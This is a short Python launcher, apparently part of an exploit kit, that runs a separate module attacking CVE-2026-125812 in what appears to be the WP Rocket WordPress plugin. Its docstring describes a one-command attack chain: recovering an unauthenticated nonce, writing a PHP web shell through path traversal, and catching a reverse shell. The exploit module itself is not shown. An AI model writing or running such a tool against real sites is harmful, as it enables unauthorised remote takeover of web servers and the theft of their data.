#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ghost_rce.py - one-line launcher for CVE-2026-125812 (author: luscious8)

    python3 ghost_rce.py http://127.0.0.1:8181

That is all that is needed. The tool then:
  * discovers the address the target can use to reach this host
  * recovers the unauthenticated rocket_beacon nonce
  * writes a PHP shell through the path traversal
  * catches a reverse shell back to a free local port

Everything remains overridable - run `python3 ghost_rce.py --help` for the
full flag set (it forwards to exploit/wprocket_ghost_rce.py).

Authorised testing only.
"""

import os
import sys

_BASE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(_BASE, "exploit"))

try:
    import wprocket_ghost_rce as ghost
except ImportError as exc:                                    # pragma: no cover
    sys.stderr.write(f"[!] cannot import exploit/wprocket_ghost_rce.py: {exc}\n")
    sys.exit(1)


if __name__ == "__main__":
    try:
        sys.exit(ghost.main())
    except KeyboardInterrupt:
        print("\ninterrupted")
        sys.exit(130)
